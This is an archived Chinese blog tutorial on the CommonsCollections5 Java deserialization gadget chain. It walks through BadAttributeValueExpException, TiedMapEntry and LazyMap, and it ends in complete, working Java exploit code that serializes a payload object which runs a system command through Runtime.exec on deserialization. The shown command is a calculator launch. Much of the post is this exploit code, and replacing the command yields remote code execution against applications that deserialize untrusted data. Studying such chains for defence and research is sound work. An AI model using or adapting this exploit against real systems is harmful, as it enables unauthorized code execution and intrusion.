---
title: Java反序列化 CC5链
author: Jasper_sec
blog_name: Jasper_sec
blog_url: https://jaspersec.top/
source_url: https://jaspersec.top/posts/2557877581.html
published_at: '2023-12-23'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java
- CC
- 反序列化
summary: 参考链接https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/CommonsCollections5.java 环境搭建Commons.Collections
  3.2.1jdk8u65 利用链分析后面都和CC1...
license: 版权归原作者所有
content_hash: sha256:b77c3764056fba6ac831b86fa5a4ddce22aa34f9cd15fb01ad69d4d6bcbed58b
---

> **原文标题**：Java反序列化 CC5链
> **作者 / 博客**：Jasper_sec（[Jasper_sec](https://jaspersec.top/)）
> **原文链接**：<https://jaspersec.top/posts/2557877581.html>
> **发布日期**：2023-12-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 参考链接

<https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/CommonsCollections5.java>

# 环境搭建

Commons.Collections 3.2.1
jdk8u65

# 利用链分析

后面都和CC1-LazyMap一样，前面的话，改了下调用lazyMap.get的函数和入口类，没啥好分析的

```
/*
	Gadget chain:
        ObjectInputStream.readObject()
            BadAttributeValueExpException.readObject()
                TiedMapEntry.toString()
                    LazyMap.get()
                        ChainedTransformer.transform()
                            ConstantTransformer.transform()
                            InvokerTransformer.transform()
                                Method.invoke()
                                    Class.getMethod()
                            InvokerTransformer.transform()
                                Method.invoke()
                                    Runtime.getRuntime()
                            InvokerTransformer.transform()
                                Method.invoke()
                                    Runtime.exec()
 */
```

# Exp编写

## LazyMap.get()

这里复习一下CC1-LazyMap，通过lazyMap.get(“xxx”);即可触发命令执行

```java
public class TestCC5 {
    public static void main(String[] args) throws Exception{
        Transformer[] transformers =  new Transformer[]{
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
            new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class}, new Object[]{null,null}),
            new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"Calc"})
        };
        Transformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object,Object> hashMap = new HashMap<>();
        hashMap.put("key1","value1");
        LazyMap lazyMap = (LazyMap) LazyMap.decorate(hashMap,chainedTransformer);
        lazyMap.get("Jasper");
    }
}
```

## TiedMapEntry.toString()

toString()会调用到map.get(key)，通过构造函数设置map=lazyMap即可接上链条。

![image.png](./images/01.webp)

```java
//CC1-LazyMap 后半段
Transformer[] transformers =  new Transformer[]{
        new ConstantTransformer(Runtime.class),
        new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
        new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class}, new Object[]{null,null}),
        new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"Calc"})
};
Transformer chainedTransformer = new ChainedTransformer(transformers);
HashMap<Object,Object> hashMap = new HashMap<>();
hashMap.put("key","value");
Map lazyMap = (Map) LazyMap.decorate(hashMap,chainedTransformer);
//        lazyMap.get("Jasper");
// 前半段不同的
TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "jasper");
tiedMapEntry.toString();
```

![image.png](./images/02.webp)

## BadAttributeValueExpException.readObject()

这里有现成的toString方法，只需要把val给改成tiedMapEntry就好，而这个val是反序列化的时候获得的序列化流里的名字为”val”的Field，这里我们把他设置成tiedMapEntry就行。

![image.png](./images/03.webp)

需要注意在BadAttributeValueExpException的**构造函数里也会执行val.toString()**，为了避免在反序列化前就触发链条，我们不在构造函数里设置val，我们还是用老方法，先改空值，再改回去。

- BadAttributeValueExpException的构造函数传null，val赋值为null，获得badAttributeValueExpException对象
- 通过反射badAttributeValueExpException设置对象的val值

  ```java
  //传入null，避免提前触发链条，后面反射改值
  BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
  Class clazz =  BadAttributeValueExpException.class;
  Field valField = clazz.getDeclaredField("val");
  valField.setAccessible(true);
  valField.set(badAttributeValueExpException,tiedMapEntry);
  ```

## 最终Exp

```java
public class TestCC5 {
    public static void main(String[] args) throws Exception{
        //CC1-LazyMap 后半段
        Transformer[] transformers =  new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class}, new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"Calc"})
        };
        Transformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object,Object> hashMap = new HashMap<>();
        hashMap.put("key","value");
        Map lazyMap = (Map) LazyMap.decorate(hashMap,chainedTransformer);
//        lazyMap.get("Jasper");
        // 前半段不同的
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "jasper");
//        tiedMapEntry.toString();
        //传入null，避免提前触发链条，后面反射改值
        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(null);
        Class clazz =  BadAttributeValueExpException.class;
        Field valField = clazz.getDeclaredField("val");
        valField.setAccessible(true);
        valField.set(badAttributeValueExpException,tiedMapEntry);

        serialize(badAttributeValueExpException);
        unserialize();

    }
    public static void serialize(Object o) throws Exception{
        FileOutputStream fos = new FileOutputStream("object.ser");
        ObjectOutputStream os = new ObjectOutputStream(fos);
        os.writeObject(o);

        System.out.println("序列化完成...");
    }

    public static void unserialize() throws Exception{
        FileInputStream fis = new FileInputStream("object.ser");
        ObjectInputStream ois = new ObjectInputStream(fis);
        //反序列化执行readObject()方法
        Object o =  ois.readObject();
        ois.close();
        fis.close();

        System.out.println("反序列化完成...");
    }
}
```

![image.png](./images/04.webp)

# 总结

本质就是在LazyMap.get()的基础上换了个入口类，可以和CC1-LazyMap、CC6对比着看。
